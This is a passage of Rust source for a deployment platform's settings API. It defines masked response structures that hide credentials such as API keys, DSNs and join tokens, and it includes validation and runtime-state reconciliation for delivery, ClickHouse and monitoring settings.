    /// Upstream request/connection timeouts (hard ceiling + defaults) applied
    /// by the proxy to customer app traffic. No sensitive content.
    pub request_timeouts: RequestTimeoutSettings,
    /// Per-upstream concurrent-connection cap applied by the proxy to
    /// customer app traffic. No sensitive content. See issue #646.
    pub connection_limits: temps_config::ConnectionLimitSettings,
    /// Upper bounds a project/environment override may not exceed. No
    /// sensitive content — this is operator policy the settings UI edits
    /// directly. Unenforced by default.
    pub tenant_resource_ceilings: temps_config::TenantResourceCeilings,
    /// Whether admins may apply a release from the console. This is the
    /// database-backed toggle only — a server started with
    /// `--disable-self-update` refuses regardless of what this says, which
    /// `GET /settings/update` reports as the authoritative answer.
    pub self_update: temps_config::SelfUpdateSettings,
    /// Deployment-image retention policy. No sensitive content, passed through
    /// as-is so the settings UI can show and edit the system-wide default.
    pub image_retention: ImageRetentionSettings,
    /// MCP (Model Context Protocol) server toggle (ADR-039). No sensitive
    /// content — passed through as-is so the settings UI can show and edit it.
    pub mcp_server: temps_config::McpServerSettings,
    /// Revision of these settings. Send it back as `expected_revision` when
    /// saving, so a save made by someone else since this read is not
    /// silently reverted.
    pub revision: String,
}

fn conflicting_delivery_defaults(settings: &AppSettings) -> bool {
    settings.cloudflare_new_projects && settings.bunny_new_projects
}

/// Delivery providers this save switches on as the default for new projects.
///
/// Only a transition from off to on is checked for availability: a default
/// that was valid when saved and whose provider was disconnected later must
/// not make every unrelated settings save fail. Project creation degrades such
/// a stale default to "no delivery" instead.
fn newly_enabled_delivery_defaults(
    stored: &AppSettings,
    submitted: &AppSettings,
) -> Vec<&'static str> {
    let mut enabled = Vec::new();
    if submitted.cloudflare_new_projects && !stored.cloudflare_new_projects {
        enabled.push("cloudflare");
    }
    if submitted.bunny_new_projects && !stored.bunny_new_projects {
        enabled.push("bunny");
    }
    enabled
}

/// Refuse a delivery default that project creation could not honour: both
/// providers at once, or a provider with no usable DNS provider/profile.
async fn validate_delivery_defaults(
    config_service: &ConfigService,
    stored: &AppSettings,
    submitted: &AppSettings,
) -> Result<(), Problem> {
    if conflicting_delivery_defaults(submitted) {
        return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
            .title("Conflicting Delivery Defaults")
            .detail("Choose Cloudflare or Bunny for new projects; both cannot be enabled globally at once.")
            .build());
    }
    for provider in newly_enabled_delivery_defaults(stored, submitted) {
        let reason = config_service
            .delivery_default_unavailable_reason(provider)
            .await
            .map_err(|error| {
                error!(
                    "Could not check whether delivery provider {} is usable before enabling it as the new-project default: {}",
                    provider, error
                );
                ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
                    .title("Settings Save Aborted")
                    .detail(format!(
                        "Could not check whether {provider} delivery is configured before enabling it for new projects; nothing was saved: {error}"
                    ))
                    .build()
            })?;
        if let Some(reason) = reason {
            return Err(ErrorBuilder::new(StatusCode::BAD_REQUEST)
                .title("Delivery Provider Not Configured")
                .detail(format!("{reason}. Nothing was saved."))
                .value("provider", provider)
                .build());
        }
    }
    Ok(())
}

/// Geolocation settings with the MaxMind license key masked.
///
/// The stored value is AES-256-GCM ciphertext, and neither it nor the
/// plaintext is ever returned: the UI only needs to know whether a key is
/// saved, so it can render the "leave blank to keep current" affordance the
/// email-provider credentials use. The refresh metadata below is reported
/// read-only — it is written by the refresh job, not by a settings save.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct GeoSettingsMasked {
    /// `null` means the effective default (24 hours).
    pub refresh_interval_hours: Option<u32>,
    /// `null` means the effective default (30 days).
    pub stale_lookup_days: Option<u32>,
    /// Refresh cadence actually applied, with defaults and bounds resolved.
    pub effective_refresh_interval_hours: u32,
    /// Staleness window actually applied, with defaults and bounds resolved.
    pub effective_stale_lookup_days: u32,
    /// True when a MaxMind license key is stored. The key is never returned.
    pub maxmind_license_key_saved: bool,
    /// When new database bytes were last installed (ISO 8601, UTC).
    pub last_refreshed_at: Option<String>,
    /// `maxmind_official` or `bundled_github`.
    pub source: Option<String>,
    /// When a refresh was last attempted, successful or not (ISO 8601, UTC).
    pub last_check_at: Option<String>,
    /// The most recent refresh attempt: `ok`, `error`, or why it downloaded
    /// nothing (`skipped_no_license_key`, `skipped_private_server`). `null`
    /// when none has run yet
    pub last_check_status: Option<String>,
    /// Redacted reason the last refresh failed. Never contains the key.
    pub last_error: Option<String>,
}

impl From<temps_config::GeoSettings> for GeoSettingsMasked {
    fn from(geo: temps_config::GeoSettings) -> Self {
        Self {
            refresh_interval_hours: geo.refresh_interval_hours,
            stale_lookup_days: geo.stale_lookup_days,
            effective_refresh_interval_hours: geo.effective_refresh_interval_hours(),
            effective_stale_lookup_days: geo.effective_stale_lookup_days(),
            maxmind_license_key_saved: geo.license_key_configured(),
            last_refreshed_at: geo.last_refreshed_at.map(iso8601),
            source: geo.source,
            last_check_at: geo.last_check_at.map(iso8601),
            last_check_status: geo.last_check_status,
            last_error: geo.last_error,
        }
    }
}

/// OTLP ingest settings as returned by `GET /settings`.
///
/// The S3 archive access key and secret key are stored as AES-256-GCM
/// ciphertext; neither the ciphertext nor the plaintext is ever returned. The
/// UI only needs to know whether they are saved ("leave blank to keep").
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct OtelIngestSettingsMasked {
    pub rate_limit_requests: u32,
    pub rate_limit_window_secs: u64,
    /// `null` (or `0`) means per-project quotas are disabled.
    pub quota_gb_per_project: Option<u64>,
    pub enable_health_compute: bool,
    pub enable_anomaly_detection: bool,
    pub s3_archive: OtelS3ArchiveSettingsMasked,
}

/// OTel S3 log archive settings with credentials reduced to booleans.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct OtelS3ArchiveSettingsMasked {
    pub region: Option<String>,
    pub endpoint: Option<String>,
    pub bucket: Option<String>,
    pub prefix: String,
    /// True when an access key is stored. The key is never returned.
    pub access_key_saved: bool,
    /// True when a secret key is stored. The key is never returned.
    pub secret_key_saved: bool,
    /// Whether archival has everything it needs (region, bucket, both keys).
    pub configured: bool,
}

impl From<temps_config::OtelIngestSettings> for OtelIngestSettingsMasked {
    fn from(otel: temps_config::OtelIngestSettings) -> Self {
        let archive = otel.s3_archive;
        Self {
            rate_limit_requests: otel.rate_limit_requests,
            rate_limit_window_secs: otel.rate_limit_window_secs,
            quota_gb_per_project: otel.quota_gb_per_project,
            enable_health_compute: otel.enable_health_compute,
            enable_anomaly_detection: otel.enable_anomaly_detection,
            s3_archive: OtelS3ArchiveSettingsMasked {
                access_key_saved: archive.access_key_configured(),
                secret_key_saved: archive.secret_key_configured(),
                configured: archive.is_configured(),
                region: archive.region,
                endpoint: archive.endpoint,
                bucket: archive.bucket,
                prefix: archive.prefix,
            },
        }
    }
}

fn iso8601(value: chrono::DateTime<chrono::Utc>) -> String {
    value.to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
}

/// Where the connection to the instance's ClickHouse server stands.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum ClickHouseConnectionState {
    /// `TEMPS_CLICKHOUSE_*` is not (fully) set; ClickHouse-backed features use
    /// TimescaleDB.
    NotConfigured,
    /// Configured, but no probe has finished yet (startup, or the probe task
    /// is not running in this process).
    NotChecked,
    /// The server answered and its response decoded.
    Reachable,
    /// The last probe failed. See `failure_kind` and `detail`.
    Failing,
}

/// Why the last ClickHouse probe failed.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
#[serde(rename_all = "snake_case")]
pub enum ClickHouseFailureKind {
    /// The server answered in a codec the client cannot decode. Waiting does
    /// not help: change the server's `network_compression_method` or set
    /// Temps' compression to `none`.
    Decode,
    /// Connection refused/reset, DNS failure or timeout.
    Unreachable,
    /// The server answered and rejected the request.
    Server,
    Other,
}

impl From<temps_clickhouse::FailureKind> for ClickHouseFailureKind {
    fn from(kind: temps_clickhouse::FailureKind) -> Self {
        match kind {
            temps_clickhouse::FailureKind::Decode => ClickHouseFailureKind::Decode,
            temps_clickhouse::FailureKind::Unreachable => ClickHouseFailureKind::Unreachable,
            temps_clickhouse::FailureKind::Server => ClickHouseFailureKind::Server,
            temps_clickhouse::FailureKind::Other => ClickHouseFailureKind::Other,
        }
    }
}

/// Result of the ClickHouse startup/background probe. Carries no credentials:
/// `host` is `host[:port]` only.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct ClickHouseConnectionStatus {
    pub state: ClickHouseConnectionState,
    /// `host[:port]` of the configured server.
    pub host: Option<String>,
    pub database: Option<String>,
    /// Server version from the last successful probe, e.g. `26.9.17`.
    pub server_version: Option<String>,
    /// Set when `state` is `failing`.
    pub failure_kind: Option<ClickHouseFailureKind>,
    /// Full operator-facing description of the failure.
    pub detail: Option<String>,
    /// For decode failures: the compression method byte seen on the wire,
    /// e.g. `zstd (0x90)`.
    pub observed_compression_method: Option<String>,
    /// What to do about the failure, when there is a known remedy.
    pub remedy: Option<String>,
    /// When the last probe finished (ISO 8601, `Z`).
    pub last_checked_at: Option<String>,
}

impl ClickHouseConnectionStatus {
    fn not_configured() -> Self {
        Self {
            state: ClickHouseConnectionState::NotConfigured,
            host: None,
            database: None,
            server_version: None,
            failure_kind: None,
            detail: None,
            observed_compression_method: None,
            remedy: None,
            last_checked_at: None,
        }
    }

    fn from_snapshot(snapshot: temps_clickhouse::HealthSnapshot) -> Self {
        use temps_clickhouse::ConnectionState;

        let mut status = Self {
            state: ClickHouseConnectionState::NotChecked,
            host: Some(snapshot.host),
            database: Some(snapshot.database),
            server_version: None,
            failure_kind: None,
            detail: None,
            observed_compression_method: None,
            remedy: None,
            last_checked_at: snapshot.last_checked_at.map(iso8601),
        };
        match snapshot.state {
            ConnectionState::NotChecked => {}
            ConnectionState::Reachable { server_version } => {
                status.state = ClickHouseConnectionState::Reachable;
                status.server_version = Some(server_version);
            }
            ConnectionState::Failing {
                kind,
                message,
                observed_method,
                remedy,
            } => {
                status.state = ClickHouseConnectionState::Failing;
                status.failure_kind = Some(kind.into());
                status.detail = Some(message);
                status.observed_compression_method = observed_method.map(|m| m.to_string());
                status.remedy = remedy.map(str::to_string);
            }
        }
        status
    }
}

/// ClickHouse wire compression and connection state, as the settings page
/// needs them. Not a credential holder: the connection string is never echoed.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct ClickHouseSettingsResponse {
    /// Whether the instance has a ClickHouse connection
    /// (`TEMPS_CLICKHOUSE_*`). When `false` the compression setting is stored
    /// but has nothing to apply to yet.
    pub configured: bool,
    /// Why ClickHouse is unavailable, when `configured` is `false`.
    pub reason: Option<String>,
    /// Console path where the operator manages this, when `configured` is
    /// `false` or the probe is failing.
    pub setup_path: Option<String>,
    /// The stored mode: what the next start will use.
    pub compression: ClickHouseCompression,
    /// The mode the running process built its ClickHouse clients with.
    /// `None` when ClickHouse is not configured.
    pub effective_compression: Option<ClickHouseCompression>,
    /// True when `compression` differs from `effective_compression`: the
    /// stored change takes effect on the next restart.
    pub restart_required: bool,
    /// The modes that can be chosen.
    pub available_compressions: Vec<ClickHouseCompression>,
    /// Result of the last connection probe.
    pub connection: ClickHouseConnectionStatus,
}

/// Console path of the settings page where ClickHouse is managed.
const CLICKHOUSE_SETTINGS_PATH: &str = "/settings/metrics-monitoring";

impl ClickHouseSettingsResponse {
    fn from_stored(compression: ClickHouseCompression) -> Self {
        Self {
            configured: false,
            reason: None,
            setup_path: None,
            compression,
            effective_compression: None,
            restart_required: false,
            available_compressions: ClickHouseCompression::ALL.to_vec(),
            connection: ClickHouseConnectionStatus::not_configured(),
        }
    }

    /// Fill in what the running process knows. `effective` and `health` are
    /// `None` when ClickHouse is not configured.
    fn with_runtime_state(
        mut self,
        configured: bool,
        effective: ClickHouseCompression,
        health: Option<temps_clickhouse::HealthSnapshot>,
    ) -> Self {
        self.configured = configured;
        if !configured {
            self.reason = Some(
                "ClickHouse is not configured on this instance. Set TEMPS_CLICKHOUSE_URL, \
                 TEMPS_CLICKHOUSE_USER and TEMPS_CLICKHOUSE_PASSWORD (TEMPS_CLICKHOUSE_DATABASE \
                 is optional) and restart Temps; until then analytics, traces, proxy logs and \
                 metrics use TimescaleDB. The compression mode below is stored and applied once \
                 ClickHouse is configured."
                    .to_string(),
            );
            self.setup_path = Some(CLICKHOUSE_SETTINGS_PATH.to_string());
            return self;
        }

        self.effective_compression = Some(effective);
        self.restart_required = self.compression != effective;
        self.connection = match health {
            Some(snapshot) => ClickHouseConnectionStatus::from_snapshot(snapshot),
            None => {
                let mut status = ClickHouseConnectionStatus::not_configured();
                status.state = ClickHouseConnectionState::NotChecked;
                status
            }
        };
        if self.connection.state == ClickHouseConnectionState::Failing {
            self.setup_path = Some(CLICKHOUSE_SETTINGS_PATH.to_string());
        }
        self
    }
}

/// Monitoring settings with the ClickHouse DSN masked.
///
/// `clickhouse_url` can embed credentials (`http://user:pass@host`), so it is
/// reported only as a boolean (`clickhouse_url_set`) rather than echoed back —
/// consistent with how the DNS API key and Docker registry password are masked.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct MonitoringSettingsMasked {
    pub enabled: bool,
    pub store: MetricsStoreKind,
    pub scrape_interval_secs: u64,
    pub retention_raw_days: u32,
    pub retention_hourly_days: u32,
    pub retention_daily_years: u32,
    /// True when a ClickHouse DSN is configured. The DSN itself is never
    /// returned over HTTP because it may contain credentials.
    pub clickhouse_url_set: bool,
}

impl From<temps_config::MonitoringSettings> for MonitoringSettingsMasked {
    fn from(m: temps_config::MonitoringSettings) -> Self {
        Self {
            enabled: m.enabled,
            store: m.store,
            scrape_interval_secs: m.scrape_interval_secs,
            retention_raw_days: m.retention_raw_days,
            retention_hourly_days: m.retention_hourly_days,
            retention_daily_years: m.retention_daily_years,
            clickhouse_url_set: m
                .clickhouse_url
                .as_ref()
                .is_some_and(|u| !u.trim().is_empty()),
        }
    }
}

/// Agent sandbox settings with masked per-provider credentials.
/// Each provider entry reports only whether a credential is saved, not
/// the encrypted blob itself. Non-sensitive fields (auth_type, default_model,
/// extra) are passed through so the UI can render provider-specific state.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct AgentSandboxSettingsMasked {
    pub default_provider: String,
    pub providers: std::collections::HashMap<String, ProviderConfigMasked>,
    // Legacy top-level credential — reported only as a boolean
    pub api_key_saved: bool,
    pub auth_type: String,
    pub enabled: bool,
    pub runtime: String,
    pub custom_image: String,
    pub cpu_limit: f64,
    pub memory_limit_mb: u64,
    pub network_mode: String,
    pub sandbox_backend: String,
    /// Operator ceiling for a sandbox create request's `cpu_limit`; `null` = built-in.
    #[schema(minimum = 0.01)]
    pub max_cpu_limit: Option<f64>,
    /// Operator ceiling for `memory_limit_mb`; `null` = built-in.
    #[schema(minimum = 6)]
    pub max_memory_limit_mb: Option<u64>,
    /// Operator ceiling for `pids_limit`; `null` = built-in.
    #[schema(minimum = 1)]
    pub max_pids_limit: Option<i64>,
    /// Most live sandboxes per user; `null` = unlimited.
    #[schema(minimum = 1)]
    pub max_sandboxes_per_user: Option<u32>,
    /// Days a stopped ephemeral sandbox is kept before it is destroyed;
    /// `null` = the default (7), `0` = keep stopped sandboxes forever.
    /// Workspace sandboxes are never destroyed by this.
    #[schema(minimum = 0, maximum = 3650)]
    pub stopped_sandbox_retention_days: Option<u32>,
}

#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct ProviderConfigMasked {
    pub auth_type: String,
    /// True if a credential is stored for this provider. The encrypted blob
    /// is never returned over HTTP.
    pub credential_saved: bool,
    pub default_model: Option<String>,
    pub extra: serde_json::Value,
}

/// Preview gateway settings with `shared_secret` elided.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct PreviewGatewaySettingsMasked {
    /// Whether Temps runs the shared preview gateway. Read-only here: it is
    /// changed through `PATCH /preview-gateway/settings`, and a generic
    /// `PUT /settings` keeps the stored value.
    pub enabled: bool,
    pub image: String,
    pub host_port: u16,
    pub auto_upgrade: bool,
    pub shared_secret_set: bool,
}

/// Multi-node settings with `join_token_hash` elided.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct MultiNodeSettingsMasked {
    pub has_join_token: bool,
    pub private_address: Option<String>,
    /// Whether control-plane↔agent mutual TLS is enforced.
    pub require_mtls: bool,
    /// Whether the deprecated shared join token is still accepted.
    pub legacy_shared_token_enabled: bool,
    /// SHA-256 fingerprint of the cluster CA certificate (public — operators can
    /// verify it out of band; the CA private key is never exposed).
    pub cluster_ca_fingerprint: Option<String>,
    /// Effective cluster-wide container address pool. `None` only when the
    /// singleton network configuration could not be read.
    pub cluster_network: Option<ClusterNetworkSettings>,
    /// Node resource-alert thresholds (percent); `None` = that alert disabled.
    pub node_cpu_alert_percent: Option<f64>,
    pub node_memory_alert_percent: Option<f64>,
    pub node_disk_alert_percent: Option<f64>,
    /// Seconds without a heartbeat before a node's workloads are failed over;
    /// `None` = automatic failover disabled.
    pub node_failover_after_secs: Option<u64>,
}

/// Read-only cluster network state. The pool is changed through
/// `PUT /settings/cluster-network` or `temps network setup-multi-node`, which
/// refuse while any allocation is in use (ADR 056). `locked` means only that
/// allocations exist: allocations never applied are re-assigned by a change,
/// so whether it is allowed now is `GET /settings/cluster-network`'s
/// `can_change`.
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema, PartialEq, Eq)]
pub struct ClusterNetworkSettings {
    pub compute_pool_cidr: String,
    pub subnet_prefix_len: u8,
    pub allocation_count: u64,
    pub locked: bool,
}

/// DNS provider settings with masked sensitive fields
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct DnsProviderSettingsMasked {
    pub provider: String,
    pub cloudflare_api_key: Option<String>, // Will be masked as "******" if set
}

/// Docker registry settings with masked sensitive fields
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct DockerRegistrySettingsMasked {
    pub enabled: bool,
    pub registry_url: Option<String>,
    pub username: Option<String>,
    pub password: Option<String>, // Will be masked as "******" if set
    pub tls_verify: bool,
    pub ca_certificate: Option<String>,
}

impl From<AppSettings> for AppSettingsResponse {
    fn from(settings: AppSettings) -> Self {
        // Resolved before the literal below starts moving fields out of
        // `settings`; absence means "never configured", which reads as default.
        let self_update = settings.self_update();
        let expose_platform_identity = settings.expose_platform_identity();
        let trust_loopback_forwarded_ip = settings.trust_loopback_forwarded_ip();
        Self {
            plugin_installation_reporting_enabled: settings.plugin_installation_reporting_enabled,
            external_url: settings.external_url,
            internal_url: settings.internal_url,
            public_ingress_url: settings.public_ingress_url,
            preview_domain: settings.preview_domain,
            unrouted_hosts: settings.unrouted_hosts,
            edge_target: settings.edge_target,
            cloudflare_new_projects: settings.cloudflare_new_projects,
            bunny_new_projects: settings.bunny_new_projects,
            console_force_https: settings.console_force_https,
            // Overridden by the handler via `with_proxy_port` — this struct
            // has no access to `ConfigService` here, only the DB-backed
            // `AppSettings` row. 8080 mirrors `ConfigService::proxy_port()`'s
            // own fallback so an un-reconciled response is never worse than
            // that.
            proxy_port: 8080,
            cloud: settings.cloud,
            screenshots: settings.screenshots,
            letsencrypt: settings.letsencrypt,
            dns_provider: DnsProviderSettingsMasked {
                provider: settings.dns_provider.provider,
                // Mask the API key if it exists
                cloudflare_api_key: settings
                    .dns_provider
                    .cloudflare_api_key
                    .map(|_| "******".to_string()),
            },
            security_headers: settings.security_headers,
            rate_limiting: settings.rate_limiting,
            trust_loopback_forwarded_ip,
            trusted_proxy_cidrs: settings.trusted_proxy_cidrs,
            expose_platform_identity,
            loopback_ja4_header: settings.loopback_ja4_header,
            docker_registry: DockerRegistrySettingsMasked {
                enabled: settings.docker_registry.enabled,
                registry_url: settings.docker_registry.registry_url,
                username: settings.docker_registry.username,
                // Mask the password if it exists
                password: settings
                    .docker_registry
                    .password
                    .map(|_| "******".to_string()),
                tls_verify: settings.docker_registry.tls_verify,
                ca_certificate: settings.docker_registry.ca_certificate,
            },
            registry_mirror_prefix: settings.registry_mirror_prefix,
            disk_space_alert: settings.disk_space_alert,
            container_logs: settings.container_logs,
            agent_sandbox: AgentSandboxSettingsMasked {
                default_provider: settings.agent_sandbox.default_provider,
                providers: settings
                    .agent_sandbox
                    .providers
                    .into_iter()
                    .map(|(id, cfg)| {
                        (
                            id,
                            ProviderConfigMasked {
                                auth_type: cfg.auth_type,
                                credential_saved: cfg.credentials_encrypted.is_some(),
                                default_model: cfg.default_model,
                                extra: {
                                    let mut extra = cfg.extra;
                                    if let Some(object) = extra.as_object_mut() {
                                        object.remove("credential_verified");
                                    }
                                    extra
                                },
                            },
                        )
                    })
                    .collect(),
                api_key_saved: settings.agent_sandbox.api_key_encrypted.is_some(),
                auth_type: settings.agent_sandbox.auth_type,
                enabled: settings.agent_sandbox.enabled,
                runtime: settings.agent_sandbox.runtime,
                custom_image: settings.agent_sandbox.custom_image,
                cpu_limit: settings.agent_sandbox.cpu_limit,
                memory_limit_mb: settings.agent_sandbox.memory_limit_mb,
                network_mode: settings.agent_sandbox.network_mode,
                sandbox_backend: settings
                    .agent_sandbox
                    .sandbox_backend
                    .unwrap_or_else(|| "docker".to_string()),
                max_cpu_limit: settings.agent_sandbox.max_cpu_limit,
                max_memory_limit_mb: settings.agent_sandbox.max_memory_limit_mb,
                max_pids_limit: settings.agent_sandbox.max_pids_limit,
                max_sandboxes_per_user: settings.agent_sandbox.max_sandboxes_per_user,
                stopped_sandbox_retention_days: settings
                    .agent_sandbox
                    .stopped_sandbox_retention_days,
            },
            ai_config: settings.ai_config,
            preview_gateway: PreviewGatewaySettingsMasked {
                enabled: settings.preview_gateway.enabled,
                image: settings.preview_gateway.image,
                host_port: settings.preview_gateway.host_port,
                auto_upgrade: settings.preview_gateway.auto_upgrade,
                shared_secret_set: !settings.preview_gateway.shared_secret.is_empty(),
            },
            multi_node: MultiNodeSettingsMasked {
                has_join_token: settings.multi_node.join_token_hash.is_some(),
                require_mtls: settings.multi_node.require_mtls,
                legacy_shared_token_enabled: settings.multi_node.legacy_shared_token_enabled,
                cluster_ca_fingerprint: settings
                    .multi_node
                    .cluster_ca_cert_pem
                    .as_deref()
                    .and_then(|pem| temps_core::node_pki::ca_fingerprint_sha256(pem).ok()),
                cluster_network: None,
                node_cpu_alert_percent: settings.multi_node.node_cpu_alert_percent,
                node_memory_alert_percent: settings.multi_node.node_memory_alert_percent,
                node_disk_alert_percent: settings.multi_node.node_disk_alert_percent,
                node_failover_after_secs: settings.multi_node.node_failover_after_secs,
                private_address: settings.multi_node.private_address,
            },
            // `effective_metrics_store` defaults to the configured store here;
            // the handler overrides it with the runtime-reconciled value once
            // the ClickHouse env-var state is known (via `with_effective_store`).
            effective_metrics_store: settings.monitoring.store.clone(),
            effective_observability_store: MetricsStoreKind::TimescaleDb,
            monitoring: MonitoringSettingsMasked::from(settings.monitoring),
            monitored_services_count: None,
            observability_compression: settings.observability_compression,
            observability_retention: settings.observability_retention,
            analytics_retention: settings.analytics_retention,
            clickhouse: ClickHouseSettingsResponse::from_stored(settings.clickhouse.compression),
            geo: GeoSettingsMasked::from(settings.geo),
            otel_ingest: OtelIngestSettingsMasked::from(settings.otel_ingest),
            backup_executor: settings.backup_executor,
            error_ingest: settings.error_ingest,
            insecure_tls: settings.insecure_tls,
            trusted_private_networks: settings.trusted_private_networks,
            setup_complete: settings.setup_complete,
            require_mfa_for_admins: settings.require_mfa_for_admins,
            require_mfa_for_all_users: settings.require_mfa_for_all_users,
            default_deployment_api_access: settings.default_deployment_api_access,
            session_lifetime_hours: settings.session_lifetime_hours,
            session_idle_minutes: settings.session_idle_minutes,
            require_mfa_for_sensitive_actions: settings.require_mfa_for_sensitive_actions,
            second_factor_awaits_administrator: settings.second_factor_awaits_administrator,
            on_demand_tls: settings.on_demand_tls,
            cluster_dns: settings.cluster_dns,
            build_limits: settings.build_limits,
            ai_chat_limits: settings.ai_chat_limits,
            ai_workspace_file_limits: settings.ai_workspace_file_limits,
            request_timeouts: settings.request_timeouts,
            connection_limits: settings.connection_limits,
            tenant_resource_ceilings: settings.tenant_resource_ceilings,
            self_update,
            image_retention: settings.image_retention,
            mcp_server: settings.mcp_server,
            revision: String::new(),
        }
    }
}

impl AppSettingsResponse {
    fn with_revision(mut self, revision: String) -> Self {
        self.revision = revision;
        self
    }

    fn with_cluster_network_state(
        mut self,
        state: Option<temps_config::ClusterNetworkState>,
    ) -> Self {
        self.multi_node.cluster_network = state.map(|state| ClusterNetworkSettings {
            compute_pool_cidr: state.compute_pool_cidr,
            subnet_prefix_len: state.subnet_prefix_len,
            allocation_count: state.allocation_count,
            locked: state.allocation_count > 0,
        });
        self
    }

    fn with_clickhouse_runtime_state(
        mut self,
        configured: bool,
        effective: ClickHouseCompression,
        health: Option<temps_clickhouse::HealthSnapshot>,
    ) -> Self {
        self.clickhouse = self
            .clickhouse
            .with_runtime_state(configured, effective, health);
        self
    }

    /// Reconcile `effective_metrics_store` with the server's ClickHouse
    /// configuration. The runtime only uses ClickHouse when both the
    /// `monitoring.store` toggle is `click_house` AND all `TEMPS_CLICKHOUSE_*`
    /// env vars are set (`clickhouse_enabled`); otherwise it falls back to
    /// TimescaleDB. This mirrors `build_ch_metrics_store` in the serve path so
    /// the UI reports the backend metrics actually land in.
    fn with_effective_store(mut self, clickhouse_enabled: bool) -> Self {
        self.effective_metrics_store =
            if self.monitoring.store == MetricsStoreKind::ClickHouse && clickhouse_enabled {
                MetricsStoreKind::ClickHouse
            } else {
                MetricsStoreKind::TimescaleDb
            };
        self.effective_observability_store = if clickhouse_enabled {
            MetricsStoreKind::ClickHouse
        } else {
            MetricsStoreKind::TimescaleDb
        };
        self
    }

    /// Sets the real proxy listener port, resolved from `ConfigService`
    /// (unavailable to the plain `From<AppSettings>` conversion above).
    fn with_proxy_port(mut self, proxy_port: u16) -> Self {
        self.proxy_port = proxy_port;
        self
    }

    fn with_effective_timescale_state(
        mut self,
        policies: EffectiveTelemetryPolicies,
        monitored_services_count: Option<u64>,
    ) -> Self {
        self.monitored_services_count = monitored_services_count;

        if self.effective_metrics_store == MetricsStoreKind::TimescaleDb {
            if let Some(days) = policies.metrics_raw_days {
                self.monitoring.retention_raw_days = days;
            }
            if let Some(days) = policies.metrics_hourly_days {
                self.monitoring.retention_hourly_days = days;
            }
            if let Some(years) = policies.metrics_daily_years {
                self.monitoring.retention_daily_years = years;
            }
        }

        if self.effective_observability_store == MetricsStoreKind::TimescaleDb {
            if let Some(hours) = policies.proxy_logs_compression_hours {
                self.observability_compression.proxy_logs_after_hours = hours;
            }
            if let Some(hours) = policies.otel_spans_compression_hours {
                self.observability_compression.otel_spans_after_hours = hours;
            }
            if let Some(days) = policies.proxy_logs_retention_days {
                self.observability_retention.proxy_logs_days = days;
            }
            if let Some(days) = policies.otel_spans_retention_days {
                self.observability_retention.otel_spans_days = days;
            }
        }

        if let Some(days) = policies.otel_logs_retention_days {
            self.observability_retention.otel_logs_days = days;
        }
        if self.effective_observability_store == MetricsStoreKind::TimescaleDb {
            if let Some(days) = policies.otel_metrics_retention_days {
                self.observability_retention.otel_metrics_days = days;
            }
        }

        self
    }
}

#[derive(OpenApi)]
#[openapi(
    paths(
        get_settings,
        get_update_status,
        get_update_capability,
        start_update,
        check_for_update,
        get_disk_status,
        get_feature_maturity,
        update_settings,
        generate_join_token,
        revoke_join_token,
        get_join_token_status,
        mint_enrollment_token,
        list_enrollment_tokens,
        revoke_enrollment_token,
        rotate_cluster_ca,
        refresh_route_table,
        get_public_ingress_status,
    ),
    components(schemas(
        AppSettings,
        AppSettingsResponse,
        temps_config::disk_status::DiskInfo,
        temps_config::disk_status::DiskSpaceAlert,
        temps_config::disk_status::DiskSpaceCheckResult,
        ContainerLogSettings,
        ClusterDnsSettings,
        OnDemandTlsSettings,
        CloudSettings,
        PublicHostnameStrategy,
        DnsProviderSettingsMasked,
        DockerRegistrySettingsMasked,
        AgentSandboxSettingsMasked,
        ProviderConfigMasked,
        PreviewGatewaySettingsMasked,
        MultiNodeSettingsMasked,
        MonitoringSettingsMasked,
        ObservabilityCompressionSettings,
        ObservabilityRetentionSettings,
        temps_config::AnalyticsRetentionSettings,
        ClickHouseSettingsResponse,
        ClickHouseConnectionStatus,
        ClickHouseConnectionState,
        ClickHouseFailureKind,
        ClickHouseCompression,
        temps_config::ClickHouseSettings,
        MetricsStoreKind,
        SettingsUpdateResponse,
        UpdateSettingsRequest,
        GenerateJoinTokenResponse,
        JoinTokenStatusResponse,
        MintEnrollmentTokenRequest,
        MintEnrollmentTokenResponse,
        EnrollmentTokenInfo,
        EnrollmentTokenListResponse,
        RotateClusterCaRequest,
        RotateClusterCaResponse,
        RouteRefreshResponse,
        PublicIngressStatusResponse,
        temps_config::public_ingress::PublicIngressSource,
        UpdateStatusResponse,
        UpdateCapabilityResponse,
        StartUpdateRequest,
        StartUpdateResponse,
        temps_config::SelfUpdateSettings,
        temps_core::SelfUpdateAttempt,
        temps_core::SelfUpdateBlocker,
        temps_core::SelfUpdateHandoffBlocker,
        temps_core::SelfUpdatePath,
        temps_core::SelfUpdatePhase,
        temps_core::SelfUpdateRestartMode,
        temps_core::SelfUpdateStatus,
        temps_core::ReleaseCheckResult,
        temps_core::ReleaseComparison,
        temps_core::SupervisorKind,
        temps_core::worker_install::WorkerInstall,
        temps_core::feature_maturity::FeatureMaturity,
        temps_core::feature_maturity::Maturity,
    )),
    info(
        title = "Settings API",
        description = "API endpoints for managing application settings. \
        Provides configuration management for system-wide settings.",
        version = "1.0.0"
    )
)]
pub struct SettingsApiDoc;

pub fn configure_routes() -> Router<Arc<SettingsState>> {
    Router::new()
        .route("/settings", get(get_settings))
        .route("/settings", put(update_settings))
        .route("/settings/update-status", get(get_update_status))
        .route(
            "/settings/update",
